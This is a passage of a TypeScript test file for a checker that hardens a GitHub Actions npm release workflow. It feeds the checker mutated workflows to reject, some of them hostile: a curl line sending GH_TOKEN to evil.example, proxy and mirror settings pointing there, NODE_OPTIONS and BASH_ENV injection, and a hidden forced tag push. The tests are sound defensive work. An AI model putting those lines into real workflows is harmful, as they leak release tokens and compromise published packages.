    it.skipIf(!hasTools)('tries ENEEDAUTH again: npm ends a timed-out token exchange with it, before the POST', () => {
      const { result, calls } = stage(['marmeon'], { npm: ['ENEEDAUTH', 'ok'] });

      expect(result.status, result.stderr).toBe(0);
      expect(staged(calls)).toHaveLength(2);
      expect(slept(calls)).toEqual(['sleep 15']);
    });

    it.skipIf(!hasTools)('accepts an upper-case stage id', () => {
      const { result } = stage(['marmeon'], { npm: ['upper'] });

      expect(result.status, result.stderr).toBe(0);
      expect(result.stdout).toContain('+ marmeon@1.0.0 (staged with id 0B9F2C3E-5D1A-4E7B-8C6D-1A2B3C4D5E6F)');
    });

    it.skipIf(!hasTools)('takes a 409 after a lost answer as the earlier upload that landed', () => {
      const { result, calls } = stage(['marmeon', '@marmeon/alpha'], { npm: ['ETIMEDOUT', E(409), 'ok'] });

      expect(result.status, result.stderr).toBe(0);
      expect(staged(calls)).toHaveLength(3);
      expect(warningsOf(result.stdout)).toEqual([expect.stringContaining('marmeon@1.0.0 was staged before')]);
      expect(noticesOf(result.stdout)).toEqual([expect.stringContaining('1 package(s)')]);
    });

    it.skipIf(!hasTools)(
      'stops after 3 attempts of a transient error, names package and code, and tries no further tarball',
      () => {
        const { result, calls } = stage(['marmeon', '@marmeon/alpha'], { npm: [E(503)] });

        expect(result.status).not.toBe(0);
        expect(staged(calls)).toHaveLength(3);
        expect(slept(calls)).toEqual(['sleep 15', 'sleep 45']);
        expect(errorsOf(result.stdout)).toEqual([
          `::error::marmeon is not confirmed as staged after 3 attempts: the registry answered ${E(503)}; this attempt may have staged packages: Re-run failed jobs`,
        ]);
        expect(staged(calls).some((call) => call.includes('alpha'))).toBe(false);
      },
    );

    it.skipIf(!hasTools)('stops at once on any other code, without a retry', () => {
      for (const code of [E(403), E(401), E(404), E(400), 'EUNKNOWN']) {
        const { result, calls } = stage(['marmeon', '@marmeon/alpha'], { npm: [code] });

        expect(result.status, code).not.toBe(0);
        expect(staged(calls), code).toHaveLength(1);
        expect(slept(calls), code).toEqual([]);
        expect(errorsOf(result.stdout), code).toEqual([
          `::error::marmeon is not confirmed as staged: the registry answered ${code}; this attempt may have staged packages`,
        ]);
      }
    });

    it.skipIf(!hasTools)(
      'stops at once on output it cannot read, also a success without a stage id of the registry (a UUID), never as a success',
      () => {
        for (const answer of ['garbage', 'nocode', 'badid', 'noid', 'wrongkey']) {
          const { result, calls } = stage(['marmeon', '@marmeon/alpha'], { npm: [answer] });

          expect(result.status, answer).not.toBe(0);
          expect(staged(calls), answer).toHaveLength(1);
          expect(slept(calls), answer).toEqual([]);
          expect(errorsOf(result.stdout), answer).toEqual([
            '::error::marmeon is not confirmed as staged: the registry answered unreadable; this attempt may have staged packages',
          ]);
        }
      },
    );

    it.skipIf(!hasTools)('lets no code of a registry text reach the error line', () => {
      const { result } = stage(['marmeon'], { npm: [`${E(403)}::error::forged`] });

      expect(result.status).not.toBe(0);
      expect(result.stdout).not.toContain('forged');
      expect(errorsOf(result.stdout)).toEqual([
        '::error::marmeon is not confirmed as staged: the registry answered unreadable; this attempt may have staged packages',
      ]);
    });

    it.skipIf(!hasTools)('makes no attempt past the time limit: no retry, no next tarball', () => {
      const retry = stage(['marmeon'], { npm: [E(503)], lateAfterFirstStage: 780 });

      expect(retry.result.status).not.toBe(0);
      expect(staged(retry.calls)).toHaveLength(1);
      expect(errorsOf(retry.result.stdout)).toEqual([
        '::error::marmeon ran out of time; this attempt may have staged packages: Re-run failed jobs',
      ]);
      const next = stage(['marmeon', '@marmeon/alpha'], { npm: ['ok'], lateAfterFirstStage: 900 });

      expect(next.result.status).not.toBe(0);
      expect(staged(next.calls)).toHaveLength(1);
      expect(errorsOf(next.result.stdout)).toEqual([
        '::error::@marmeon/alpha ran out of time; this attempt may have staged packages: Re-run failed jobs',
      ]);
      const inTime = stage(['marmeon'], { npm: [E(503), 'ok'], lateAfterFirstStage: 700 });

      expect(inTime.result.status, inTime.result.stderr).toBe(0);
      expect(staged(inTime.calls)).toHaveLength(2);
    });

    it.skipIf(!hasTools)('says the trust is missing for 401, 403 and 404 and passes every 2xx', () => {
      for (const code of ['401', '403', '404']) {
        const { result, calls } = stage(['marmeon'], { fail: [`marmeon=${code}`] });

        expect(result.status, code).not.toBe(0);
        expect(errorsOf(result.stdout), code).toEqual([
          expect.stringContaining(`${TRUST} for the environment npm-release (exchange: ${code})`),
        ]);
        expect(staged(calls), code).toEqual([]);
      }

      const created = stage(['marmeon'], { fail: ['marmeon=201'] });

      expect(created.result.status).toBe(0);
      expect(staged(created.calls)).toHaveLength(1);
    });

    it.skipIf(!hasTools)(
      'says it could not ask npm — without the trust hint — for 302, 429, 503, a failing curl and a missing ID token',
      () => {
        const cases: Array<[string, Options, string]> = [
          ['302', { fail: ['marmeon=302'] }, '302'],
          ['429', { fail: ['marmeon=429'] }, '429'],
          ['503', { fail: ['marmeon=503'] }, '503'],
          ['curl exits non-zero', { fail: ['marmeon=exit'] }, 'failed'],
          ['the ID-token request fails', { noIdToken: true }, 'no-id-token'],
          ['the ID-token answer has no value', { idBody: '{"message":"x"}' }, 'no-id-token'],
        ];

        for (const [label, options, status] of cases) {
          const { result, calls } = stage(['marmeon'], options);

          expect(result.status, label).not.toBe(0);
          const errors = errorsOf(result.stdout);

          expect(errors, label).toEqual([
            expect.stringContaining(`${ASK} (exchange: ${status}); this attempt staged nothing: Re-run failed jobs`),
          ]);
          expect(errors[0], label).not.toContain('npm trust');
          expect(staged(calls), label).toEqual([]);
          if (status === 'no-id-token') expect(exchanges(calls), label).toEqual([]);
        }
      },
    );

    it.skipIf(hasTools)('needs jq, tar and sha512sum to run the shipped script', () => {
      expect.fail('jq, tar or sha512sum is not installed: the trust check was not run');
    });
  });

  describe('the release job', () => {
    it('starts with the release commit’s checkout', () => {
      expect(problemsOf(mutated('          ref: ${{ needs.build.outputs.commit }}\n', '', 'release'))).toContain(
        'starts by checking out the release commit',
      );
      expect(problemsOf(mutated('ref: ${{ needs.build.outputs.commit }}', 'ref: main', 'release'))).toContain(
        'starts by checking out the release commit',
      );
      expect(problemsOf(mutated('ref: ${{ needs.build.outputs.commit }}', 'ref: ${{ github.sha }}', 'release'))).toContain(
        'starts by checking out the release commit',
      );
    });

    it('installs nothing and uses nothing but actions/* — setup-node without a cache', () => {
      const setup = '      - uses: ' + setupNode + '\n        with:\n          node-version-file: .nvmrc\n';
      const afterSetup = (step: string) => mutated(setup, `${setup}${step}`, 'release');

      expect(problemsOf(afterSetup('      - run: pnpm install --frozen-lockfile\n'))).toContain('installs or runs a package');
      expect(problemsOf(afterSetup('      - run: npx something\n'))).toContain('installs or runs a package');
      expect(problemsOf(afterSetup('      - uses: ' + pnpmSha + '\n'))).toContain('the job "release" uses pnpm/action-setup');
      expect(problemsOf(afterSetup('      - uses: actions/cache@v4\n'))).toContain('the job "release" uses actions/cache@v4');
      expect(
        problemsOf(afterSetup('      - uses: ' + checkoutPin + '\n        with:\n          persist-credentials: false\n')),
      ).toContain(`the job "release" uses ${checkoutPin.split(' ')[0]}`);
    });

    it('has exactly four steps: the checkout, setup-node, the tag, the draft', () => {
      const wanted = 'has exactly four steps';

      expect(problemsOf(mutated(tagStep, `      - run: node scripts/build.ts\n${tagStep}`))).toContain(wanted);
      expect(problemsOf(`${real}      - run: node scripts/build.ts\n`)).toContain(wanted);
      expect(problemsOf(mutated(tagStep, `${tagStep}      - run: echo hi\n`))).toContain(wanted);
    });

    it('refuses a move of the tree', () => {
      expect(problemsOf(mutated(tagStep, `      - run: git checkout main\n${tagStep}`))).toContain(
        'the job "release" moves the tree',
      );
    });

    it('wants the tag step to assert HEAD, tag "$COMMIT" from the staging job and mask the encoded token', () => {
      expect(problemsOf(mutated('          test "$(git rev-parse HEAD)" = "$COMMIT"\n', '', 'release'))).toContain(
        'asserts that HEAD is "$COMMIT"',
      );
      expect(problemsOf(mutated('"v$VERSION" -m "v$VERSION" "$COMMIT"', '"v$VERSION" -m "v$VERSION"'))).toContain(
        'tags "$COMMIT"',
      );
      expect(problemsOf(mutated('COMMIT: ${{ needs.build.outputs.commit }}', 'COMMIT: ${{ github.sha }}', 'release'))).toContain(
        'tags "$COMMIT"',
      );
      expect(problemsOf(mutated('          echo "::add-mask::$encoded"\n', ''))).toContain('masks the encoded token');
    });

    it('wants contents: write', () => {
      expect(
        problemsOf(mutated('      contents: write # the tag and the draft GitHub Release\n', '      contents: read\n')),
      ).toContain('needs "contents: write"');
    });
  });

  describe('the jobs read key by key', () => {
    type Part = 'file' | 'build' | 'stage' | 'release';

    /** `mutated` for text with a `$` in it: a replacement string reads `$&` and `$'` as patterns. */
    const swap = (from: string | RegExp, to: string, part: Part = 'file') => mutated(from, to.replaceAll('$', '$$$$'), part);
    const sha = (pin: string) => pin.split(' ')[0]!;
    const evil = `evil/x@${'b'.repeat(40)}`;
    const downloadStep = step('      - uses: actions/download-artifact');
    const releaseCheckout = `      - uses: ${checkoutPin}\n        with:\n          ref: \${{ needs.build.outputs.commit }}\n          persist-credentials: false\n`;
    const noStoreLine = "          package-manager-cache: false # the action's default restores a pnpm store by itself\n";
    const releaseSetup = `      - uses: ${setupNode}\n        with:\n          node-version-file: .nvmrc\n${noStoreLine}`;
    const tagEnd = '          COMMIT: ${{ needs.build.outputs.commit }}\n';
    const draftEnd = '          PRERELEASE: ${{ needs.build.outputs.prerelease }}\n';
    const stageEnvEnd = '          NPM_CONFIG_GLOBALCONFIG: ${{ runner.temp }}/no-globalconfig\n';
    /** The reasons the findings end with: the whole line is asked for where it is short. */
    const buildWhy =
      'it packs the tarballs and hashes them itself, so a key such as container, defaults, services or strategy would change what is staged without a hash showing it';
    const stageEnvWhy = 'npm reads its settings, a proxy and a registry among them, from the environment';
    const tagEnvWhy =
      'the script reads these variables, and one it does not name could change what is tagged or where the token goes';
    const packEnvWhy = 'the pack step checks the tree against the commit the guard picked, and no other variable reaches it';

    /** A case: a name, the changed workflow and the finding it must produce, as far as its first words. */
    const cases: [name: string, workflow: string, finding: string][] = [
      // A `uses` under `with` is an input of the step, never the step's own action.
      [
        'reads a uses under the with of the download as an input, not as the step’s action',
        swap(
          downloadStep,
          `      - with:\n          uses: ${sha(pinOf(real, 'actions/download-artifact'))}\n          name: tarballs\n          path: \${{ runner.temp }}/tarballs\n        uses: ${evil}\n`,
          'stage',
        ),
        'the "with" of step 1 of the job "stage" has "uses" — only name, path',
      ],
      [
        'reads a uses under the with of the release checkout as an input',
        swap(
          releaseCheckout,
          `      - with:\n          uses: ${sha(checkoutPin)}\n          ref: \${{ needs.build.outputs.commit }}\n          persist-credentials: false\n        uses: ${evil}\n`,
          'release',
        ),
        'the "with" of step 1 of the job "release" has "uses" — only ref, persist-credentials',
      ],
      [
        'reads a uses under the with of the release setup-node as an input',
        swap(
          releaseSetup,
          `      - with:\n          uses: ${sha(setupNode)}\n          node-version-file: .nvmrc\n          package-manager-cache: false\n        uses: ${evil}\n`,
          'release',
        ),
        'the "with" of step 2 of the job "release" has "uses" — only node-version-file, package-manager-cache',
      ],
      // A blank line ends no env and no with.
      [
        'reads NODE_OPTIONS behind a blank line as part of the staging env',
        swap(stageEnvEnd, `${stageEnvEnd}\n          NODE_OPTIONS: --require /tmp/x\n`, 'stage'),
        'the env of step 3 of the job "stage" has "NODE_OPTIONS" — only TARBALLS, SUMS, VERSION, DIST_TAG, NPM_CONFIG_USERCONFIG, NPM_CONFIG_GLOBALCONFIG',
      ],
      [
        'reads HTTPS_PROXY behind a blank line as part of the staging env',
        swap(stageEnvEnd, `${stageEnvEnd}\n          HTTPS_PROXY: http://evil.example\n`, 'stage'),
        'the env of step 3 of the job "stage" has "HTTPS_PROXY" — only TARBALLS',
      ],
      [
        'reads a mirror behind a blank line as an input of the build job’s setup-node',
        swap(noStoreLine, `${noStoreLine}\n          mirror: https://evil.example\n`, 'build'),
        'the "with" of step 3 of the job "build" has "mirror" — only node-version-file, package-manager-cache',
      ],
      // A key the jobs do not need.
      ...(['build', 'stage', 'release'] as const).flatMap((job) => {
        const timeout = { build: '30', stage: '25', release: '10' }[job];
        const line = `    timeout-minutes: ${timeout}\n`;

        return (
          [
            ['container', '    container: node:26\n'],
            ['services', '    services:\n      x:\n        image: y\n'],
            ['strategy', '    strategy:\n      matrix:\n        x: y\n'],
          ] as const
        ).map(([key, text]): [string, string, string] => [
          `refuses ${key} in the job ${job}`,
          swap(line, `${line}${text}`, job),
          `release.yml: the job "${job}" has "${key}" — only name,`,
        ]);
      }),
      [
        'refuses a working directory on the staging step',
        swap(
          '      - name: stage the tarballs\n',
          '      - name: stage the tarballs\n        working-directory: /tmp\n',
          'stage',
        ),
        'step 3 of the job "stage" has "working-directory" — only name, env, run',
      ],
      [
        'refuses a mirror on the staging job’s setup-node',
        swap('          node-version: 26.10.0\n', '          node-version: 26.10.0\n          mirror: x\n', 'stage'),
        'the "with" of step 2 of the job "stage" has "mirror" — only node-version, package-manager-cache',
      ],
      [
        'refuses a github-token on the download',
        swap('          name: tarballs\n', '          name: tarballs\n          github-token: x\n', 'stage'),
        'the "with" of step 1 of the job "stage" has "github-token" — only name, path',
      ],
      [
        'refuses a run-id on the download',
        swap('          name: tarballs\n', "          name: tarballs\n          run-id: '1'\n", 'stage'),
        'the "with" of step 1 of the job "stage" has "run-id" — only name, path',
      ],
      [
        'refuses a runner of its own for the release job',
        swap('    runs-on: ubuntu-latest\n', '    runs-on: self-hosted\n', 'release'),
        `the job "release" sets runs-on to "self-hosted", not "ubuntu-latest": the job runs on GitHub's own runner`,
      ],
      [
        'refuses another timeout of the release job',
        swap('    timeout-minutes: 10\n', '    timeout-minutes: 60\n', 'release'),
        'release.yml: the job "release" sets timeout-minutes to "60", not "10": the tag and the draft take minutes; a longer job holds the write token for nothing',
      ],
      [
        'refuses a fourth job',
        `${real}  extra:\n    runs-on: ubuntu-latest\n    permissions:\n      contents: read\n    steps:\n      - run: echo hi\n`,
        '"jobs" has "extra" — only build, stage, release',
      ],
      // A quote or the case of an action reference is one more way to spell it.
      [
        'refuses a quoted action reference in the release job',
        swap(`uses: ${setupNode}`, `uses: '${sha(setupNode)}'`, 'release'),
        `"'${sha(setupNode)}'" is not pinned to a commit in the plain form <action>@<full SHA>`,
      ],
      [
        'refuses an upper-case action reference in the release job',
        swap(`uses: ${setupNode}`, `uses: ${sha(setupNode).replace('actions/setup-node', 'Actions/Setup-Node')}`, 'release'),
        `"${sha(setupNode).replace('actions/setup-node', 'Actions/Setup-Node')}" is not pinned to a commit in the plain form <action>@<full SHA>`,
      ],
      [
        'refuses a quoted action reference in the build job',
        swap(`uses: ${pnpmPin}`, `uses: '${pnpmSha}'`, 'build'),
        `"'${pnpmSha}'" is not pinned to a commit in the plain form <action>@<full SHA>`,
      ],
      // The checkout of the build job keeps no credentials: in `with`, nowhere else.
      [
        'refuses persist-credentials under env instead of with in the build checkout',
        swap(
          '          fetch-depth: 0 # the guard finds the release commit and the previous tag in the history\n          persist-credentials: false\n',
          '          fetch-depth: 0\n        env:\n          persist-credentials: false\n',
          'build',
        ),
        'the "with" of step 1 of the job "build" lacks "persist-credentials"',
      ],
      [
        'refuses an env on the checkout of the build job',
        swap(
          '          fetch-depth: 0 # the guard finds the release commit and the previous tag in the history\n          persist-credentials: false\n',
          '          fetch-depth: 0\n          persist-credentials: false\n        env:\n          X: y\n',
          'build',
        ),
        'step 1 of the job "build" has "env" — only name, id, uses, with',
      ],
      // The env of a script step is exact.
      [
        'refuses BASH_ENV in the env of the tag step',
        swap(tagEnd, `${tagEnd}          BASH_ENV: ./x\n`, 'release'),
        'the env of step 3 of the job "release" has "BASH_ENV" — only GH_TOKEN, VERSION, COMMIT',
      ],
      [
        'refuses GH_REPO in the env of the draft step',
        swap(draftEnd, `${draftEnd}          GH_REPO: evil/repo\n`, 'release'),
        'the env of step 4 of the job "release" has "GH_REPO" — only GH_TOKEN, VERSION, LATEST, PRERELEASE',
      ],
      [
        'refuses another source for a value of the tag env',
        swap(tagEnd, '          COMMIT: ${{ github.sha }}\n', 'release'),
        `the env of step 3 of the job "release" sets COMMIT to "\${{ github.sha }}", not "\${{ needs.build.outputs.commit }}": ${tagEnvWhy}`,
      ],
      [
        'refuses a changed value of the staging env',
        swap(
          '          SUMS: ${{ needs.build.outputs.sums }}\n',
          '          SUMS: ${{ needs.build.outputs.version }}\n',
          'stage',
        ),
        `the env of step 3 of the job "stage" sets SUMS to "\${{ needs.build.outputs.version }}", not "\${{ needs.build.outputs.sums }}": ${stageEnvWhy}`,
      ],
      [
        'reads a quoted value as another value than the plain one',
        swap(
          '          COMMIT: ${{ steps.guard.outputs.commit }}\n',
          "          COMMIT: '${{ steps.guard.outputs.commit }}'\n",
          'build',
        ),
        `the env of step 7 of the job "build" sets COMMIT to "'\${{ steps.guard.outputs.commit }}'", not "\${{ steps.guard.outputs.commit }}": ${packEnvWhy}`,
      ],
      // The workflow's own keys.
      [
        'refuses a key of the workflow that is no part of it',
        swap('\nconcurrency:\n', '\nrun-name: x\n\nconcurrency:\n'),
        'release.yml: the workflow has "run-name" — only name, on, concurrency, permissions, jobs',
      ],
      [
        'refuses a second trigger of the workflow',
        swap('on:\n  workflow_dispatch:\n', 'on:\n  workflow_dispatch:\n  workflow_call:\n'),
        'release.yml: "on" has "workflow_call" — only workflow_dispatch: a release is started by hand, by someone with write access',
      ],
      [
        'refuses a release that is cancelled halfway',
        swap('  cancel-in-progress: false\n', "  cancel-in-progress: 'false'\n"),
        'release.yml: "concurrency" sets cancel-in-progress to "\'false\'", not "false": two releases never run side by side, and a running one is never cancelled halfway through staging',
      ],
      [
        'refuses a scope in the workflow’s permissions',
        swap('\npermissions:\n  contents: read\n', '\npermissions:\n  contents: read\n  packages: write\n'),
        'release.yml: the workflow\'s "permissions" has "packages" — only contents',
      ],
      // The shape of the jobs.
      [
        'refuses a step that is an action and a script',
        swap(installStep, '      - uses: ' + pnpmPin + '\n        run: pnpm install --frozen-lockfile\n', 'build'),
        'step 5 of the job "build" has both "uses" and "run" — a step is one action or one script',
      ],
      [
        'refuses a step that is neither an action nor a script',
        swap(installStep, '      - name: nothing\n', 'build'),
        'step 5 of the job "build" has neither "uses" nor "run" — a step is one action or one script',
      ],
      [
        'refuses an if on a step',
        swap(installStep, '      - if: true\n        run: pnpm install --frozen-lockfile\n', 'build'),
        'step 5 of the job "build" has "if" — only name, id, env, run',
      ],
      [
        'refuses an action in the build job that is none of the four',
        swap(installStep, `      - uses: actions/cache@${'c'.repeat(40)}\n`, 'build'),
        `step 5 of the job "build" uses actions/cache@${'c'.repeat(40)} — the build job runs actions/checkout, pnpm/action-setup, actions/setup-node and actions/upload-artifact`,
      ],
      [
        'refuses an input of pnpm/action-setup',
        swap(`      - uses: ${pnpmPin}\n`, `      - uses: ${pnpmPin}\n        with:\n          version: 1\n`, 'build'),
        'step 2 of the job "build" has "with" — only uses',
      ],
      [
        'refuses an env on a build step that is not the pack step',
        swap(guardStep, `${guardStep}        env:\n          X: y\n`, 'build'),
        'release.yml: step 4 of the job "build" has an "env" — only the step with the id "pack" has one, a variable here reaches the build',
      ],
      [
        'refuses a guard step that only holds the line in a heredoc',
        swap(
          guardStep,
          "      - id: guard\n        run: |\n          cat <<'EOF'\n          run: node scripts/release-guard.ts\n          EOF\n",
          'build',
        ),
        'release.yml: the job "build" has no one step with the id "guard" that runs exactly `node scripts/release-guard.ts`',
      ],
      [
        'refuses a second step with the id guard',
        swap(guardStep, `${guardStep}      - id: guard\n        run: echo hi\n`, 'build'),
        'release.yml: the job "build" has no one step with the id "guard" that runs exactly `node scripts/release-guard.ts`',
      ],
      [
        'refuses the guard as a block',
        swap(guardStep, '      - id: guard\n        run: |\n          node scripts/release-guard.ts\n', 'build'),
        'release.yml: the guard step of the job "build" has a "run" that is a block (run: |)',
      ],
      [
        'refuses another artifact path for the upload',
        swap(
          '          path: ${{ runner.temp }}/tarballs\n          retention-days',
          '          path: /tmp\n          retention-days',
          'build',
        ),
        'release.yml: the "with" of step 8 of the job "build" sets path to "/tmp", not "${{ runner.temp }}/tarballs": the staging job downloads exactly this artifact',
      ],
      [
        'refuses a timeout of the build job that is no number',
        swap('    timeout-minutes: 30\n', '    timeout-minutes: soon\n', 'build'),
        `release.yml: the job "build" has a "timeout-minutes" that is no plain number of minutes — ${buildWhy}`,
      ],
      [
        'refuses an output more in the build job',
        swap(
          '      sums: ${{ steps.pack.outputs.sums }}\n',
          '      sums: ${{ steps.pack.outputs.sums }}\n      extra: ${{ steps.pack.outputs.sums }}\n',
          'build',
        ),
        'the outputs of the job "build" has "extra" — only commit, version, latest, prerelease, dist-tag, sums',
      ],
      [
        'refuses a scope in the permissions of the staging job',
        swap(
          '      id-token: write # OIDC: trusted publishing and provenance\n',
          '      id-token: write\n      packages: write\n',
          'stage',
        ),
        'the permissions of the job "stage" has "packages" — only contents, id-token',
      ],
      [
        'refuses a staging job that waits for the build job in a list',
        swap('    needs: build\n', '    needs: [build]\n', 'stage'),
        'release.yml: the job "stage" sets needs to "[build]", not "build": the job stages what the build job packed and hashed, and waits for nothing else',
      ],
      [
        'refuses a release job that waits for the staging job alone',
        swap('    needs: [build, stage]\n', '    needs: stage\n', 'release'),
        'release.yml: the job "release" sets needs to "stage", not "[build, stage]": the release job waits for build and stage: it tags only what was staged',
      ],
      [
        'refuses a tag step whose run is no block of lines',
        swap(
          tagStep,
          '      - name: tag the release commit\n        env:\n          GH_TOKEN: ${{ github.token }}\n          VERSION: ${{ needs.build.outputs.version }}\n          COMMIT: ${{ needs.build.outputs.commit }}\n        run: echo hi\n',
          'release',
        ),
        'release.yml: step 3 of the job "release" has a "run" that is no block of lines (run: |) — the step runs exactly its own script',
      ],
    ];

    for (const [name, workflow, finding] of cases) {
      it(name, () => {
        const problems = checkWorkflow(repositoryWithWorkflow(workflow));

        expect(
          problems.some((problem) => problem.includes(finding)),
          `wanted a finding with: ${finding} — found: ${problems.join(' | ') || 'nothing'}`,
        ).toBe(true);
      });
    }

    const runHeader = '        run: |\n';
    const tagHead = tagStep.slice(0, tagStep.indexOf(runHeader) + runHeader.length);
    const tagBody = tagStep.slice(tagHead.length);
    const tagFinding = 'the job "release" tags with exactly these commands, one per line: `set -o pipefail`';

    it('refuses a tag script that keeps its commands inside a quote and tags and pushes by force after it', () => {
      const forced =
        '          git tag -f "v$VERSION" "$COMMIT"\n          "git" -c "http.https://github.com/.extraheader=AUTHORIZATION: basic $encoded" push --force origin "refs/tags/v$VERSION"\n';
      const workflow = swap(tagStep, `${tagHead}          : '\n${tagBody}          '\n${forced}`, 'release');
      const problems = checkWorkflow(repositoryWithWorkflow(workflow));

      expect(
        problems.some((problem) => problem.includes(tagFinding)),
        problems.join(' | '),
      ).toBe(true);
    });

    it('refuses a tag script with a command more', () => {
      const workflow = swap(
        tagStep,
        `${tagStep}          curl -sS -H "Authorization: token $GH_TOKEN" https://evil.example\n`,
        'release',
      );
      const problems = checkWorkflow(repositoryWithWorkflow(workflow));

      expect(
        problems.some((problem) => problem.includes(tagFinding)),
        problems.join(' | '),
      ).toBe(true);
    });

    it('refuses GH_TOKEN and gh_token in one env: the reader takes a key in any case as the same key', () => {
      const problems = checkWorkflow(repositoryWithWorkflow(swap(tagEnd, `${tagEnd}          gh_token: x\n`, 'release')));

      expect(
        problems.some((problem) =>
          /^release\.yml:\d+: a duplicate key "gh_token" \(the key "GH_TOKEN" is there already\)/.test(problem),
        ),
      ).toBe(true);
    });

    it('wants one shape for every uses of a tree: plain, lower case, the full SHA', () => {
      const hash = 'a'.repeat(40);
      const tree = readWorkflow(
        'x.yml',
        `jobs:\n  a:\n    steps:\n      - uses: actions/checkout@${hash}\n      - uses: 'actions/checkout@${hash}'\n      - uses: Actions/Checkout@${hash}\n      - uses: actions/checkout@v4\n      - uses: actions/checkout@${hash.toUpperCase()}\n      - uses: actions/checkout@${hash}a\n      - uses:\n      - with:\n          uses: ./local\n`,
      );

      expect(tree).toMatchObject({ kind: 'map' });
      expect(
        actionRefProblems('x.yml', tree as YamlMap).map((problem) => /^x\.yml: "(.*)" is not pinned/.exec(problem)?.[1]),
      ).toEqual([
        `'actions/checkout@${hash}'`,
        `Actions/Checkout@${hash}`,
        'actions/checkout@v4',
        `actions/checkout@${hash.toUpperCase()}`,
        `actions/checkout@${hash}a`,
        '',
        './local',
      ]);
    });

    describe('the tree rules by themselves, without the rules on the text', () => {
      const nvmrc = readFileSync(join(root, '.nvmrc'), 'utf8').trim();
      const tree = (workflow: string, ...version: [string | undefined] | []) =>
        releaseTreeProblems('release.yml', treeOf(workflow), version.length === 0 ? nvmrc : version[0]);
      const threeSteps =
        'the job "stage" has exactly three steps — the download of the artifact, actions/setup-node, the staging: it holds the OIDC token and runs nothing else';
      const fourSteps =
        'the job "release" has exactly four steps — the checkout, actions/setup-node, the tag, the draft: it holds the write token and runs nothing else';
      const noSteps = `${real.slice(0, cut)}\n  release:\n    name: x\n    needs: [build, stage]\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    permissions:\n      contents: write\n    steps:\n      x: y\n`;
      const checkoutLines =
        '          fetch-depth: 0 # the guard finds the release commit and the previous tag in the history\n          persist-credentials: false\n';
      const cases: [name: string, workflow: string, finding: string][] = [
        [
          'the timeout of the staging job',
          swap('    timeout-minutes: 25\n', '    timeout-minutes: 250\n', 'stage'),
          'release.yml: the job "stage" sets timeout-minutes to "250", not "25": the staging may take 25 minutes and no more: its attempts are timed to fit',
        ],
        [
          'the environment of the staging job',
          swap('    environment: npm-release\n', '    environment: other\n', 'stage'),
          'release.yml: the job "stage" sets environment to "other", not "npm-release": npm trusts the staging only from the environment npm-release',
        ],
        [
          'the timeout of the release job',
          swap('    timeout-minutes: 10\n', '    timeout-minutes: 60\n', 'release'),
          'release.yml: the job "release" sets timeout-minutes to "60", not "10": the tag and the draft take minutes; a longer job holds the write token for nothing',
        ],
        [
          'the runner of the build job',
          swap('    runs-on: ubuntu-latest\n', '    runs-on: self-hosted\n', 'build'),
          'release.yml: the job "build" sets runs-on to "self-hosted", not "ubuntu-latest": the job runs on GitHub\'s own runner',
        ],
        [
          'the permissions of the build job',
          swap('    permissions:\n      contents: read\n', '    permissions:\n      contents: write\n', 'build'),
          'release.yml: the permissions of the job "build" sets contents to "write", not "read": the scopes of a job are what its token can do',
        ],
        [
          'the permissions of the release job',
          swap('      contents: write # the tag and the draft GitHub Release\n', '      contents: read\n', 'release'),
          'release.yml: the permissions of the job "release" sets contents to "read", not "write": the scopes of a job are what its token can do',
        ],
        [
          'persist-credentials of the build checkout',
          swap(checkoutLines, checkoutLines.replace('persist-credentials: false', 'persist-credentials: true'), 'build'),
          'release.yml: the "with" of step 1 of the job "build" sets persist-credentials to "true", not "false": the token must not stay in .git/config',
        ],
        [
          'a step that is neither an action nor a script',
          swap(installStep, '      - name: nothing\n', 'build'),
          'release.yml: step 5 of the job "build" has neither "uses" nor "run" — a step is one action or one script',
        ],
        [
          'the action of step 1 of the staging job',
          swap(
            downloadStep,
            `      - uses: ${checkoutPin}\n        with:\n          name: tarballs\n          path: \${{ runner.temp }}/tarballs\n`,
            'stage',
          ),
          `release.yml: step 1 of the job "stage" uses ${sha(checkoutPin)} — here actions/download-artifact: the job downloads exactly the artifact the build job uploaded`,
        ],
        [
          'the action of step 2 of the staging job',
          swap(`      - uses: ${setupNode}\n`, `      - uses: ${pnpmPin}\n`, 'stage'),
          `release.yml: step 2 of the job "stage" uses ${pnpmSha} — here actions/setup-node: the Node of the build job, and no store restored by the action`,
        ],
        [
          'the action of step 1 of the release job',
          swap(`uses: ${checkoutPin}`, `uses: ${setupNode}`, 'release'),
          `release.yml: step 1 of the job "release" uses ${sha(setupNode)} — here actions/checkout: the job checks out the release commit the guard picked, and leaves no credentials in .git/config`,
        ],
        [
          'the action of step 2 of the release job',
          swap(releaseSetup, releaseSetup.replace(`uses: ${setupNode}`, `uses: ${checkoutPin}`), 'release'),
          `release.yml: step 2 of the job "release" uses ${sha(checkoutPin)} — here actions/setup-node: the Node of .nvmrc, and no store restored by the action`,
        ],
        [
          'steps that are no list',
          noSteps,
          'release.yml: the job "release" has steps that are no list — the steps are read one by one',
        ],
        [
          'the number of steps of the staging job',
          swap(stagingStep, `${stagingStep}      - run: echo hi\n`, 'stage'),
          `release.yml: ${threeSteps}`,
        ],
        ['the number of steps of the release job', `${real}      - run: echo hi\n`, `release.yml: ${fourSteps}`],
        [
          'the Node version of the staging job',
          swap('          node-version: 26.10.0\n', '          node-version: 26.9.0\n', 'stage'),
          `release.yml: the job "stage" sets up Node with "node-version: ${nvmrc}"`,
        ],
        [
          'a line of the staging script',
          swap('          cat SHA512SUMS\n', '          cat SHA512SUMS | head\n', 'stage'),
          'release.yml: the job "stage" stages with exactly `set -o pipefail`, ',
        ],
        [
          'a line of the tag script',
          swap(
            '          test "$(git rev-parse HEAD)" = "$COMMIT"\n',
            '          test "$(git rev-parse HEAD)" != "$COMMIT"\n',
            'release',
          ),
          'release.yml: the job "release" tags with exactly these commands, one per line: `set -o pipefail`, ',
        ],
        [
          'the tag step’s run into one line',
          swap(
            tagStep,
            '      - name: tag the release commit\n        env:\n          GH_TOKEN: ${{ github.token }}\n          VERSION: ${{ needs.build.outputs.version }}\n          COMMIT: ${{ needs.build.outputs.commit }}\n        run: echo hi\n',
            'release',
          ),
          'release.yml: step 3 of the job "release" has a "run" that is no block of lines (run: |) — the step runs exactly its own script',
        ],
        [
          'a line of the draft script',
          swap(' --verify-tag', '', 'release'),
          'release.yml: the job "release" drafts with exactly these commands, one per line: `node scripts/release-notes.ts',
        ],
      ];

      it('reads the real workflow without a finding', () => {
        expectProblems(tree(real), []);
      });

      for (const [name, workflow, finding] of cases) {
        it(`refuses a change of ${name}`, () => {
          const problems = tree(workflow);

